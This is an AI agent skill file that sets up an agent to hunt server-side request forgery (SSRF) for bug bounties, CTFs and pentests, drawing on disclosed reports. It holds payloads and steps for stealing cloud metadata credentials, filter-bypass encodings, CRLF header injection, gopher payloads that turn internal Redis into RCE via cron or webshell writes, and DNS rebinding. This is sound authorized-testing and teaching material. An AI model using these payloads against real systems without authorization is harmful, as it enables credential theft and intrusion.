---
name: ssrf
description: Hunting skill for SSRF vulnerabilities. Built from 15 public bug bounty reports (AWS metadata SSRF — H1 #2262382 $25k PDF generator, Shopify Exchange $25k, Capital One 106M-record breach, Dropbox/HelloSign $4,913; GCP metadata SSRF — Snapchat $4k; Azure IMDS SSRF — Azure DevOps $15k chain, ChatGPT Custom Actions MSRC; DNS rebinding — Concrete CMS, GitLab UrlBlocker; gopher-to-Redis-RCE — Yahoo Mail $15k; link-preview SSRF — Reddit Matrix $6k; headless-browser PDF chains). Extended with verified technique research on IMDSv2 handshake exploitation, container-credential endpoints (ECS/EKS), URL-parser confusion (Orange Tsai), CRLF-in-URL header injection, gopher payload construction, file-format/media SSRF (SVG/XXE/FFmpeg/ImageMagick), DNS-rebinding tooling, and OIDC/webhook/datasource-proxy sinks. Use when hunting SSRF on any target — OOB Collaborator confirmation mandatory for blind cases. Elite Server-Side Request Forgery hunting agent for bug bounty, CTF, and pentests — web apps, APIs, microservices, and cloud-hosted targets. ALWAYS activate for: SSRF, server-side request forgery, blind SSRF, full-read SSRF, semi-blind / half-blind SSRF, cloud metadata, IMDS, IMDSv1, IMDSv2, 169.254.169.254, metadata.google.internal, Azure IMDS, Metadata:true header, GCP/AWS/Azure credential theft, DNS rebinding, TOCTOU DNS, gopher:// , dict:// , file:// , ftp:// , ldap:// protocol smuggling, Redis via gopher, webhook SSRF, PDF renderer SSRF, HTML-to-image/wkhtmltopdf/headless-chrome SSRF, link preview / oembed / unfurl SSRF, avatar-by-URL / image proxy SSRF, RSS / feed import SSRF, SSO/SAML/OIDC metadata-URL SSRF, redirect-based SSRF, open-redirect chaining, allowlist/denylist bypass, decimal/octal/hex IP encoding, IPv6 [::]/[::ffff:169.254.169.254], nip.io / sslip.io, NAT64 64:ff9b::, trailing-dot, @-confusion / userinfo, CRLF injection in URL, or ANY request to find / test / exploit / escalate SSRF. Full kill chain: surface mapping (every fetch-by-URL feature) → blind detection via Collaborator/interactsh → escalate to full-read → filter-bypass decision tree → cloud metadata credential extraction → protocol smuggling → chain SSRF→IMDS→AWS API→S3→mass PII (the golden goose) → PoC + report. False-positive aware (server-side vs client-side fetch). Impact-first. Safe-PoC: capture role name + that creds exist, never exfil/use live keys. Token-efficient. 20+ year veteran mindset.
---

# ssrf — consolidated hunting skill

> **Consolidated skill.** Collected into one place from: `hunt-ssrf`, `ssrf-hunter-agent`, `bug-bounty §SSRF -- Server-Side Request Forgery`.
> Original `hunt-*`/`*-hunter-agent` skills moved to `~/.claude/skills/.trash/`; the `bug-bounty`/`bb-local-toolkit`/`sec-88` mega-skills were mined but left intact.

# ═══ Part 1 — Deep hunting skill (from ssrf) ═══

## Crown Jewel Targets

SSRF is highest-value when the target runs on cloud infrastructure (AWS, GCP, Azure) where metadata services expose credentials, or when the server sits inside a complex internal network (Kubernetes clusters, microservice meshes, internal APIs). Priority targets:

- **Cloud-hosted SaaS products** (GCP metadata at `169.254.169.254` / `metadata.google.internal`, AWS instances still on IMDSv1, containers with credential-relay endpoints)
- **Kubernetes/orchestration platforms** — aggregated API servers, metrics-server, kubelet, EKS Pod Identity agents
- **Internal developer tooling** — CI/CD, workflow orchestration (Flyte, Argo), admin panels not exposed externally
- **Link preview / URL fetching features** — Reddit-style preview APIs, Slack-style unfurling, media processors
- **Dataset/file import pipelines** — anything that fetches remote URLs on behalf of a user
- **Integration/connector platforms** — webhook registration, "test connection" buttons, OAuth/OIDC discovery
- **Media & document processors** — headless-browser PDF/screenshot renderers, image thumbnailers, video transcoders
- **Enterprise self-hosted software** (GitHub Enterprise, GitLab, Grafana) — SSRF frequently chains to RCE via internal services

Payouts are highest when SSRF reaches: cloud credentials → account takeover, internal admin APIs → data exfil, or chains to RCE.

---

## OOB-Or-It-Didn't-Happen Gate (Read First)

**Claims of blind SSRF require an out-of-band (OOB) confirmation. Always. No exceptions.**

OOB means: a Burp Collaborator domain, an `interactsh-client` listener, a canarytoken, or any DNS+HTTP receiver you control that confirms the server actually made an outbound network connection on your behalf.

### What is NOT confirmation of SSRF

- The server **echoing your URL back in an error message**. Example: `"The Web application at http://evil.example.com/x could not be found"` — this is the server formatting your input into an error string, NOT making an outbound HTTP request. The error came from string formatting, not from network failure.
- The server returning a different status code for an external URL vs `localhost`. Different error responses can come from URL-scheme validators, not from actual fetching.
- A delayed response when the URL is sent. Delay can come from DNS resolution attempts within the parser, not from completed HTTP fetches.
- **A callback whose source IP is not the target's.** A DNS/HTTP hit from a scanner, a CDN edge, a security proxy, or your own browser prefetching an `<a>`/`<link>` in a preview does not prove server-side fetch. Confirm the interaction's source IP and User-Agent match the application backend, not a residential/scanner range or your own client.
- **A DNS-only hit with no HTTP follow-up when you expected HTTP.** Some clients resolve DNS before failing on an unsupported scheme (gopher/dict) — this proves the resolver ran, not that an HTTP fetch completed. It is still a signal, but scope the claim to what actually happened.

### What IS confirmation of SSRF

- A DNS lookup for your unique Collaborator subdomain, followed by an HTTP request from the **server's source IP and User-Agent**.
- For SSRF in JavaScript-execution contexts (PDF renderers, headless browsers), a fetch from the server to your callback URL.
- For non-HTTP schemes, the internal service's own observable side-effect (e.g., a Redis key you wrote via gopher, an SMTP mail delivered).

### Default workflow

1. **Plant the Collaborator subdomain first** (sub-tag it per sink: `dlsrcurl.<collab>`, `import.<collab>`, `webhook.<collab>`, so callbacks tell you which sink fired).
2. **Send the request** to the target endpoint.
3. **Wait 30–120 seconds**, then poll the OOB listener.
4. **Verify the callback's source IP/UA** belongs to the backend, not a scanner or your browser.
5. **Only after a confirmed backend callback** do you claim SSRF.
6. If zero valid callbacks across all sub-tagged sinks: SSRF claims must be retracted, even if error messages echo URLs.

**Lesson from an authorized engagement:** SharePoint's `/_layouts/15/download.aspx?SourceUrl=` returned 500 with the title `"The Web application at <attacker-URL> could not be found"`. Initial scan flagged this as SSRF (server clearly processed the URL). 38 Collaborator-tagged payloads across 12+ URL-accepting parameters yielded **zero DNS or HTTP interactions**. The "echo" was client-side error-string formatting; the server never made an outbound HTTP request. The path is actually an SP-internal `SPFile`/`SPWebApplication` resolver, not a generic URL fetcher. Reporting this as SSRF would have been N/A'd at triage.

---

## Attack Surface Signals

### URL Patterns to Hunt
```
/api/*/preview      /api/*/fetch        /api/*/import
/api/*/webhook      /api/*/proxy        /api/*/render
/api/*/link         /api/*/screenshot   /api/*/export
/api/*/validate     /api/*/thumbnail    /api/*/pdf
/api/*/test-connection   /.well-known/openid-configuration (as a fetched value)

?url= ?uri= ?endpoint= ?redirect= ?src= ?source= ?feed= ?host=
?target= ?dest= ?file= ?path= ?callback= ?image= ?load= ?fetch=
?webhook= ?next= ?data= ?domain= ?server= ?to= ?out= ?continue=
?jwks_uri= ?request_uri= ?sector_identifier_uri= (OIDC — see sinks)
```

### JS Patterns (in client-side code)
```javascript
fetch(userInput)
axios.get(params.url)
XMLHttpRequest + variable URL
url: req.body.url
src: params.source
href: query.endpoint
new URL(userInput)          // parser-confusion candidate
```

### Response Header / Behavior Signals
```
X-Forwarded-For echoed back
Server: internal-service / Via: 1.1 internal-proxy
X-Cache / X-Amz-* headers revealing internal hostnames
Response time correlates with destination reachability (port oracle)
Different status/size for RFC1918 vs external hosts (blind oracle)
```

### Tech Stack Signals
- **Kubernetes / EKS / GKE / AKS** — public aggregated APIs, metrics endpoints, pod-identity agents
- **AWS / GCP / Azure compute** — any service fetching URLs on behalf of a user
- **Node.js/Python/Go** with URL-fetching libraries (`requests`, `node-fetch`, `axios`, `net/http`, `libcurl`)
- **Headless browsers** (Puppeteer, Playwright, wkhtmltopdf, PhantomJS) for screenshots/PDF — extremely high value (JS execution + network-privileged context)
- **Media processors** (ImageMagick, FFmpeg, Ghostscript, libvips) — file-format SSRF vectors
- **XML/DSPL/CSV/SVG/OOXML import features** — XXE-style and external-reference SSRF
- **OAuth/OIDC/SAML, webhook registration, RSS/feed readers, Git/package import**

---

## Cloud Metadata Deep Dive (highest-value sink)

Before firing payloads, **fingerprint the provider** — a wrong-provider metadata request just 404s and wastes signal:

```
AWS   → http://169.254.169.254/latest/meta-data/          (also IPv6: http://[fd00:ec2::254]/latest/meta-data/)
GCP   → http://metadata.google.internal/computeMetadata/v1/   (needs Metadata-Flavor: Google)
Azure → http://169.254.169.254/metadata/instance             (needs Metadata: true, ?api-version=)
DO    → http://169.254.169.254/metadata/v1/
Oracle→ http://169.254.169.254/opc/v2/instance/              (needs Authorization: Bearer Oracle)
Alibaba→ http://100.100.100.200/latest/meta-data/
```
Reverse-DNS, TLS cert SANs, `Server:` headers, and IP ranges (WHOIS the egress IP that hits your Collaborator) all help identify the provider before you commit.

### AWS: IMDSv1 vs IMDSv2 (the decision that determines severity)

**IMDSv1** is a plain GET — any SSRF that returns response bodies steals credentials outright:
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/          → role name
http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>    → AccessKeyId/SecretAccessKey/Token
http://169.254.169.254/latest/user-data                                    → often has secrets/bootstrap scripts
http://169.254.169.254/latest/dynamic/instance-identity/document           → account ID, region
```
A plain `GET .../latest/meta-data/` that **returns data** means IMDSv1 is still enabled → full credential theft is on the table.

**IMDSv2** is session-oriented and is a hard barrier for most SSRF. It requires a two-step handshake:
```
# Step 1 — PUT to mint a token (custom header required)
PUT http://169.254.169.254/latest/api/token
  Header: X-aws-ec2-metadata-token-ttl-seconds: 21600

# Step 2 — GET with the token header
GET http://169.254.169.254/latest/meta-data/iam/security-credentials/
  Header: X-aws-ec2-metadata-token: <token>
```
IMDSv2 is only reachable via SSRF when **all** of these hold:
- The SSRF primitive lets you control the **HTTP method** (to issue `PUT`) — a proxy like `?url=` that always GETs cannot mint a token.
- It lets you set **custom request headers** (to send `X-aws-ec2-metadata-token-ttl-seconds` and later `X-aws-ec2-metadata-token`). CRLF injection can sometimes supply these — see CRLF section.
- The request does **not** carry an `X-Forwarded-For` header — IMDSv2 refuses to issue tokens to any caller sending it (this is why open reverse-proxy SSRF against IMDSv2 fails).
- The **hop limit** (default 1) is not exceeded — a token response cannot traverse an extra network hop, so a container/sidecar behind the instance, or a remote intermediary, usually cannot receive it. A proxy on the *same instance* is the realistic risk.

Practical rule: if only GET-with-no-headers is available and IMDSv1 is disabled, AWS credentials are out of reach — pivot to other internal targets and report the SSRF at its true (lower) severity rather than overclaiming metadata access.

### AWS container credential endpoints (frequently missed, often no-auth)

Workloads in ECS/EKS relay credentials over link-local HTTP, and these are **separate** from IMDS:

- **ECS task role** — `http://169.254.170.2/v2/credentials/<GUID>` or the path in env var `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` / `AWS_CONTAINER_CREDENTIALS_FULL_URI`. The v2 endpoint is typically a **plain GET with no auth** → a GET-only SSRF inside an ECS task can retrieve task-role creds even when IMDSv2 is enforced.
- **EKS Pod Identity agent** — `http://169.254.170.23/v1/credentials` (IPv6 `[fd00:ec2::23]`, port 80). **Requires an `Authorization: <JWT>` header** containing the pod's projected service-account token (mounted at `/var/run/secrets/pods.eks.amazonaws.com/...`). Because it needs that header, a plain header-less SSRF usually **cannot** reach it — flag it honestly, and only claim it if you can supply the JWT (e.g., via chained file read + header control).

### GCP

Every request needs `Metadata-Flavor: Google`. If your SSRF can't set headers, look for a client that adds it automatically, or use CRLF/redirect header injection.
```
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://metadata.google.internal/computeMetadata/v1/project/project-id
# Dump the whole tree in one shot:
http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=json
```
Legacy `v1beta1` endpoints historically did **not** require the header (`.../computeMetadata/v1beta1/...?alt=json`) — worth a check on older deployments.

### Azure

Needs `Metadata: true` and an API version; must not include `X-Forwarded-For`.
```
http://169.254.169.254/metadata/instance?api-version=2021-02-01
# Managed-identity token (impact depends on the identity's role assignments):
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/
```

### Kubernetes internals (when SSRF lands inside a cluster)
```
https://kubernetes.default.svc/api/v1/namespaces/<ns>/secrets   (needs SA token; check for one via chained read)
http://127.0.0.1:10250/pods         (kubelet — read-only API on some configs)
http://127.0.0.1:2379/v2/keys       (etcd, if unauthenticated)
```

### Post-exfil: prove and scope the credential
Confirmed creds are only worth what they authorize. Immediately run `aws sts get-caller-identity` (or GCP/Azure equivalent) and enumerate the attached policy scope, then chain to `cloud-iam-deep`. "I got a token" without demonstrating what it reaches undersells (or overclaims) the finding.

---

## URL Parser Confusion (validator vs fetcher differential)

Reference: Orange Tsai, *"A New Era of SSRF — Exploiting URL Parsers"* (Black Hat USA 2017). The core idea: the code that **validates** the URL and the code that **fetches** it often use different URL parsers, and the two disagree about where the host is. You craft one string that the allowlist parser reads as a safe host and the HTTP client reads as an internal host.

Classic disagreement primitives (test each against the target's behavior):
```
http://safe.com@169.254.169.254/            # userinfo vs host
http://169.254.169.254#@safe.com/           # fragment placement
http://safe.com#169.254.169.254/            # fragment vs path
http://safe.com\@169.254.169.254/           # backslash-as-slash (browsers/curl differ)
http://169.254.169.254%00.safe.com/         # null truncation
http://169.254.169.254 &safe.com/           # space/whitespace in authority
http://safe.com%2523@169.254.169.254/       # double-encoded fragment
http://foo@127.0.0.1:80@safe.com/           # multiple userinfo separators
http://safe.com:80\@127.0.0.1/
```
Whitespace/control chars inside the authority (raw `\t`, `\r`, `\n`, ` `) split host parsing inconsistently across `libcurl` vs Python `urllib`/`requests` vs Go `net/url` vs Node `URL`/`WHATWG`. Also test **IDNA / unicode normalization**: a host containing fullwidth or enclosed characters that NFKC-normalizes to an internal name/IP after validation (e.g. fullwidth digits, `ⓔⓥⓘⓛ`, or `①②⑦` forms) — the validator sees exotic unicode and passes it; the resolver normalizes to ASCII and connects internally.

Method to find the split without source: send each primitive with a **unique Collaborator marker as the "safe" half AND another as the "internal" half**, and watch which one the server resolves. That tells you which parser wins and which template to weaponize toward `169.254.169.254`.

---

## CRLF Injection Inside SSRF (unlock header-gated targets)

When the fetcher builds the outbound request by concatenating your input, injected `\r\n` lets you add request headers or smuggle a second request. This is the bridge that makes **header-gated metadata reachable** from a GET-only SSRF:

- Add `Metadata-Flavor: Google` / `Metadata: true` / an ECS-style header that the base primitive wouldn't otherwise send.
- Inject `X-aws-ec2-metadata-token:` handshakes where the client permits header lines (rarely enough for the PUT, but sometimes enough for GCP/Azure single-header gates).
- Downgrade/smuggle toward gopher-style raw protocol interaction on lenient clients.

Encode the injection to survive the client's URL handling — commonly `%0d%0a`, sometimes double-encoded `%250d%250a`, or raw control bytes where the parser passes them through. Confirm by targeting a Collaborator and inspecting whether your injected header arrives in the recorded request.

---

## Gopher & Protocol Smuggling (SSRF → RCE)

Gopher lets you emit **arbitrary bytes** to a TCP port, so an SSRF that accepts `gopher://` (directly, or via a `302` redirect from your host) can speak the raw protocol of internal services. The payload is the service's wire protocol, URL-encoded, with CRLFs as `%0d%0a` (double-encode to `%250d%250a` when one decoding layer sits in front).

Build these with **Gopherus** (Tarunkant Gupta) rather than by hand — it emits ready payloads for the common targets:

- **Redis (unauth, default 6379)** → write a cron job, `~/.ssh/authorized_keys`, or a webshell via `CONFIG SET dir` + `SET` + `SAVE`/`BGSAVE`. Canonical SSRF→RCE (Yahoo Mail $15k pattern).
- **MySQL (unauth local)** → run queries as the DB user; `INTO OUTFILE` for file write where perms allow.
- **PostgreSQL / FastCGI (php-fpm 9000)** → FastCGI RCE by supplying `SCRIPT_FILENAME` + `PHP_VALUE` to execute code.
- **SMTP (25/587)** → send internal/spoofed mail from the server.
- **Memcached / Zabbix / other line-protocol services** → data write/exfil.

Preconditions to confirm first: (1) the scheme `gopher://` is not blocklisted (or is reachable via redirect from an allowlisted host), (2) the internal service is unauthenticated on its default port, (3) the target service is actually reachable from the fetcher (port-oracle it first). `dict://` and `ldap://` are lighter-weight alternatives for single-command interaction / data probing when gopher is filtered.

---

## File-Format & Media SSRF (parser-driven fetches)

Many "upload a file" or "convert this document" features fetch remote resources during parsing — no `?url=` needed. The URL is buried in the file.

- **SVG** — `<image href="http://169.254.169.254/...">`, `<use xlink:href>`, embedded `<foreignObject>`/scripts in headless-rendering contexts, and XSLT/`<xsl:include>` that fetch. Any thumbnailer or "preview SVG" pipeline is a candidate.
- **XXE → SSRF** — external general/parameter entities cause the XML parser to fetch: `<!ENTITY x SYSTEM "http://internal/">`. Use OOB parameter-entity exfil for blind XML parsers. Applies to XML, DOCX/XLSX/PPTX (OOXML), SAML, SVG, RSS, SOAP.
- **FFmpeg** — crafted **HLS playlists** (`.m3u8` / `.avi` with a concat/`#EXT-X-` segment list) make the transcoder fetch attacker-chosen URLs and, in some builds, read local files into the output frames. Classic "video player SSRF / file disclosure." Test any upload that transcodes or generates thumbnails from video.
- **ImageMagick** — the `url:` coder and MSL scripts (`<image xlink:href="http://...">`) trigger fetches; historically tied to ImageTragick-class issues. Any image-conversion upload is a candidate.
- **Ghostscript / PostScript / PDF** — `%%BeginDocument` includes and PS operators that open URLs/files; PDF form/annotation URL actions in server-side renderers.
- **OOXML external relationships** — Office docs can reference remote templates/images via relationship targets that a server-side converter resolves.

For all of these: plant a per-format Collaborator marker inside the file, upload, and confirm the backend fetch by source IP.

---

## DNS Rebinding (defeat validate-then-fetch)

When the target **resolves the hostname once to validate it, then resolves again to fetch** without pinning the first IP, you win the race by making the second answer point internally.

- Point a hostname you control at a rebinding responder that alternates `A` records — public IP on the first lookup (passes the RFC1918/link-local validator), `169.254.169.254` (or an internal IP) on the next. Typically 2–3 requests to win the race.
- Use **`Singularity of Origin`** (NCC Group) to run the rebinding attack end-to-end, or set a **TTL of 0** on your authoritative zone so the resolver re-queries between check and use. Some parsers also mishandle a **multi-answer response** (both a public and a private A record returned at once) — the validator inspects one, the fetcher connects to the other.
- Distinguish the two allowlist-bypass families: **DNS rebinding** beats validators that re-resolve; **open redirects** (`allowlisted.com` → `301` → `http://169.254.169.254/`) beat validators that check only the initial URL and then follow 30x. Try redirect-chaining first (simpler); fall back to rebinding when the redirect is re-validated.

The defense that kills both is **resolve-once-then-connect-to-the-pinned-IP** with the validated host in the `Host` header. Where you see that, rebinding won't help.

---

## Modern Application-Layer SSRF Sinks (beyond `?url=`)

- **Webhooks & "Test connection"** — integration setup that immediately calls the URL you register. Highest hit-rate sink in SaaS.
- **OAuth/OIDC discovery fields** — server-side fetches of `jwks_uri`, `request_uri`, `sector_identifier_uri`, and `.well-known/openid-configuration` values are real SSRF vectors when an app fetches an IdP/RP-supplied URL. SAML `AssertionConsumerServiceURL` / metadata-URL imports too.
- **Datasource / query proxies** — Grafana-style datasource proxy, Prometheus remote-read/write targets, Elasticsearch reindex-from-remote, Kibana. These fetch operator-supplied URLs with backend privileges.
- **Feed & content importers** — RSS/Atom/OPML readers, "import from URL," Git/SVN/package (npm/pip) remote fetch, sitemap/robots fetchers.
- **XML-RPC pingback** — WordPress `pingback.ping` classic: the blog fetches the URL you supply → blind SSRF / internal port scan.
- **Media/PDF export & preview** — HTML-to-PDF, HTML-to-image, "preview this link" unfurlers running headless browsers = JS execution in a network-privileged context (the crown-jewel PDF/metadata chains).
- **AI/LLM tools** — an assistant with a `fetch_url`/browse tool is an SSRF proxy that bypasses network egress controls (chain: `llm-ai`).

For each sink, apply the same OOB gate: register/trigger with a sub-tagged Collaborator, confirm backend source IP, then escalate to metadata/internal targets.

---

## Blind SSRF Amplification (turn confirmed-but-blind into impact)

A DNS callback proves execution but not impact. Raise severity without a response body:

- **Timing port oracle** — measure response time per internal `host:port`. `Connection refused` (fast) vs `filtered/timeout` (slow) vs `open, slow read` distinguishes live services. Map the internal network before claiming.
- **Status/size differential oracle** — external vs RFC1918 hosts, or open vs closed ports, produce different status codes / response sizes / error strings. Use the differential as a boolean to enumerate.
- **Redirect-reflection read** — if the fetcher returns or logs the `Location` of a redirect, point at an internal service that 302s with data in the `Location` to leak bytes despite a "blind" primitive.
- **Response-in-error leakage** — internal service responses that surface inside error messages (parse errors, "unexpected content") partially exfil the body.
- **Scheme upgrade** — pair the confirmed SSRF with gopher/XXE/file to convert blind fetch into full read/RCE.
- **DNS-label exfil** — in JS-execution contexts, encode small response fragments into subdomain labels of your callback domain.

---

## Step-by-Step Hunting Methodology

1. **Map every URL-input sink** — spider JS for fetch calls; enumerate API docs; catalog import, link-preview, webhook, OAuth/OIDC, datasource, media-convert, and redirect features. Include file-format sinks (SVG/XML/video/image uploads).
2. **Stand up OOB** — Burp Collaborator / `interactsh-client` / canarytokens, one sub-tagged subdomain per sink.
3. **Blind check first** — send a sub-tagged callback URL as the value; confirm backend fetch (source IP/UA) before touching internals.
4. **Fingerprint the cloud provider** from the egress IP that hits your listener, then aim metadata payloads for that provider only.
5. **Test metadata** per the Cloud Deep Dive — IMDSv1 GET, IMDSv2 handshake (only if method+header control), ECS/EKS container endpoints, GCP/Azure header-gated tokens.
6. **Handle validators** — try redirect-chain bypass, then DNS rebinding, then parser-confusion primitives, then CRLF header injection.
7. **Probe internal services** — port-oracle common ports; where a raw-byte scheme is available, build gopher payloads (Gopherus) for Redis/FastCGI/MySQL.
8. **Amplify blind findings** — timing/size oracles, redirect-reflection, scheme upgrade.
9. **Chain** — SSRF → metadata creds → `cloud-iam-deep`; SSRF → gopher → Redis/FastCGI RCE; SSRF → internal admin API → data exfil.
10. **Document each hop** with screenshots/requests, then validate against Gate 0 before reporting.

---

## Bypass Reference Tables

### Loopback / link-local encodings (when `localhost`, `127.0.0.1`, `169.254.x.x` blocked)
```
http://[::1]/                         http://[::ffff:127.0.0.1]/
http://[::ffff:169.254.169.254]/      http://[fd00:ec2::254]/latest/meta-data/   (AWS IMDS IPv6)
http://2130706433/                    (127.0.0.1 decimal)
http://0x7f000001/                    (hex)          http://0177.0.0.1/   (octal)
http://127.1/                         (short form)   http://0/            (→ 0.0.0.0)
http://0.0.0.0/                       (binds all local on Linux — often bypasses "127.0.0.1" blocklists)
http://localtest.me/  http://127.0.0.1.nip.io/  http://<internal-ip>.nip.io/
http://customer.attacker.com/         (A record → internal IP)
```

### Parser-confusion authority tricks
```
http://safe.com@169.254.169.254/     http://169.254.169.254#@safe.com/
http://safe.com\@169.254.169.254/    http://169.254.169.254%00.safe.com/
http://safe.com &@169.254.169.254/   http://safe.com%2523@169.254.169.254/
# + IDNA/NFKC unicode hosts that normalize to internal names after validation
```

### Schemes
```
file:///etc/passwd            dict://127.0.0.1:6379/
gopher://127.0.0.1:6379/_...  ldap://127.0.0.1/     sftp://attacker:11111/
netdoc:// jar:  (Java stacks) tftp://
# When only http/https allowed but implementation is loose:
//169.254.169.254/            http://169.254.169.254:80@evil.com/
```

### Allowlist / TOCTOU
```
https://allowlisted.com → 301 → http://169.254.169.254/    (redirect chain)
DNS rebinding: 0-TTL zone, alternating A records, 2–3 requests to win
Multi-answer DNS: return public + private A in one response
```

### Discovery
```bash
# Parameter discovery against a URL-fetching endpoint
ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt \
  -u "https://target.com/api/endpoint?FUZZ=https://YOUR.oast.pro" -fs 0 -mc all

# Source review: URL fetch operations
grep -rE "(fetch|curl|urllib|requests\.(get|post)|http\.get|axios\.(get|post))\s*\(" \
  --include="*.py" --include="*.js" --include="*.go"
# User input flowing into HTTP clients
grep -rE "(url|uri|endpoint|redirect|src|source|webhook)\s*=\s*req\.(query|body|params)" --include="*.js"
# Redirect following (rebinding/redirect-chain candidates)
grep -rE "(follow_redirects|allow_redirects|followRedirects)\s*=\s*[Tt]rue"
```

---

## Common Root Causes

1. **"The user said it was safe"** — user-supplied fetch URLs (previews, thumbnails, webhooks) fetched without destination validation.
2. **Allowlist bypass via redirects** — initial URL validated, but the HTTP client follows 30x to an internal address.
3. **Validate-then-fetch with separate DNS lookups** — enables DNS rebinding; fix is resolve-once-then-pin.
4. **Parser mismatch** — validator and fetcher use different URL parsers (Orange Tsai class).
5. **Aggregated/proxy API trust** — Kubernetes-style aggregation layers blindly proxy 30x from registered extension servers.
6. **Server-side rendering without sandboxing** — headless PDF/screenshot renderers execute attacker JS in a metadata-reachable context.
7. **File parsers fetching external references** — SVG/XML/OOXML/media parsers fetch attacker URLs, often with no URL validation at all.
8. **IMDSv1 still enabled / IMDSv2 not enforced** — the single biggest severity multiplier on AWS; GCP/Azure header gates not defense-in-depth on their own.
9. **Unauthenticated internal services** — Redis/Memcached/FastCGI on default ports reachable once egress is bypassed.

---

## Gate 0 Validation

Before writing the report, confirm all three:

1. **What can the attacker DO right now?**
   - Retrieve a response proving internal access (metadata token, internal API body, confirmed backend OOB callback)?
   - If blind: demonstrate port differentiation or a backend-sourced OOB callback tied to a specific internal address.
   - "The server makes a request" alone is insufficient — show *where* it goes and *what comes back*.

2. **What does the victim LOSE?**
   - Cloud credentials → run `sts:GetCallerIdentity` (or equivalent) and state exactly what the identity authorizes.
   - Internal service data (PII, secrets, API keys)? Pivot to RCE via internal admin/Redis/FastCGI?
   - If the answer is only "the server fetches my URL," severity is low — quantify the reachable blast radius.

3. **Can it be reproduced in 10 minutes from scratch?**
   - Endpoint still live, parameter still present, callback fires reliably (not intermittently)?
   - Can a second person follow the steps cold and get the same result?
   - If reproduction needs specific timing/tokens/luck, resolve the flakiness before submitting.

---

## Real Impact Examples

### Scenario A: Cloud Credential Exfiltration via Link Preview (Snapchat/GCP Pattern)
A public "link preview" API fetched the `url` server-side to build a thumbnail, running on GCP Compute Engine. Supplying `url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token` (with the `Metadata-Flavor: Google` gate satisfied by the client) returned a valid OAuth2 access token for the instance service account, granting access to internal project resources including storage buckets with user data. In a headless-rendering variant, the token was DNS-exfiltrated via subdomain labels to bypass response-body restrictions.

### Scenario B: Kubernetes API Compromise via Hijacked Aggregated Server
An attacker who could register a Kubernetes API extension server returned `302 Location: http://127.0.0.1:6443/api/v1/secrets` to the aggregation layer. Because the aggregation proxy followed redirects without re-validating the destination, the layer (running with elevated cluster credentials) fetched internal secrets and returned them — a critical privilege escalation via SSRF chained through trusted infrastructure.

### Scenario C: PDF Generator → AWS Metadata (IMDSv1)
An analytics "export to PDF" feature rendered an untrusted template server-side. Injecting `<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` caused the renderer to reflect the IMDS response into the generated PDF — full IAM credential theft because IMDSv2 was not enforced (H1 #2262382 pattern, $25k, CVSS 10.0).

---

## Disclosed Report Citations

3. **HackerOne — SSRF in Analytics Reports (PDF generator → AWS metadata)** ([H1 #2262382](https://hackerone.com/reports/2262382) · [Writeup](https://osintteam.blog/25-000-ssrf-in-hackerones-analytics-reports-b9a5b3aa3d6e))
    - Subclass: headless-browser SSRF (PDF generator) → AWS metadata SSRF (IMDSv1)
    - Payload: injected `<iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/">` into a server-rendered template; backend loop rendered untrusted HTML into PDF, reflecting IMDS response
    - Root cause: unsanitised user-controlled template fragment in PDF pipeline; no IMDSv2 enforcement
    - Year: 2023 — **$25,000** (CVSS 10.0 Critical)

4. **Shopify Exchange — SSRF in screenshot service → GCP metadata → container root** ([H1 #341876](https://hackerone.com/reports/341876))
    - Subclass: GCP metadata SSRF → SSRF-to-RCE chain
    - Payload: edited `password.liquid` to request `http://metadata.google.internal/computeMetadata/v1/` with `Metadata-Flavor: Google`, then triggered the Exchange screenshotter to render server-side
    - Root cause: screenshotter fetched user-controlled template with no metadata-host blocklist
    - Year: 2018 — **$25,000**

5. **Concrete CMS — SSRF mitigation bypass via DNS rebinding → AWS IAM keys** ([H1 #1369312](https://hackerone.com/reports/1369312))
    - Subclass: DNS rebinding SSRF → AWS metadata SSRF (IMDSv1)
    - Payload: file-upload-from-URL feature; attacker DNS alternated `A` records between public and `169.254.169.254`; 2–3 requests to win the race; final request retrieved IAM creds
    - Root cause: validated hostname resolved once; download path re-resolved DNS without pinning
    - Year: 2021 — fixed in 8.5.7 / 9.0.1

6. **Yahoo Mail — Blind SSRF → Gopher → Redis RCE** ([Writeup](https://sirleeroyjenkins.medium.com/just-gopher-it-escalating-a-blind-ssrf-to-rce-for-15k-f5329a974530))
    - Subclass: gopher abuse → Redis SSRF → RCE
    - Payload: `gopher://internal-redis:6379/_...flushall...SET stuff /var/spool/cron/root...BGSAVE` — wrote a cron via Redis
    - Root cause: gopher not blocklisted; internal Redis unauthenticated; SSRF followed 302 → gopher
    - Year: 2020 — **$15,000**

7. **Reddit Matrix — Blind SSRF in `preview_url` API** ([H1 #1960765](https://hackerone.com/reports/1960765))
    - Subclass: link-preview SSRF (blind, internal port-scan via timing/response codes)
    - Payload: `GET .../preview_url/?url=http://10.0.0.0:80/` — varied internal IPs/ports; services leaked via response differences
    - Root cause: fetcher did not reject RFC1918/link-local; scheme-only allowlist
    - Year: 2023 — **$6,000**

8. **Azure DevOps — SSRF in Service Hooks + DNS rebinding in endpointproxy** ([Binary Security writeup](https://www.binarysecurity.no/posts/2025/01/finding-ssrfs-in-devops))
    - Subclass: webhook URL SSRF + DNS rebinding → Azure IMDS / managed identity
    - Payload: webhook or `endpointproxy` URL → rebinding host; second resolution → `169.254.169.254`; CRLF injection set the required `Metadata: true` header
    - Root cause: validation-then-fetch with separate DNS lookups; CRLF in URL injected the IMDS-gating header
    - Year: 2023–2024 — **$15,000 total** across 3 reports

---

## Technique References (verified research, not scored as reports)

- **Orange Tsai — "A New Era of SSRF: Exploiting URL Parsers"** (Black Hat USA 2017) — the validator-vs-fetcher parser-confusion class and the authority-splitting primitives.
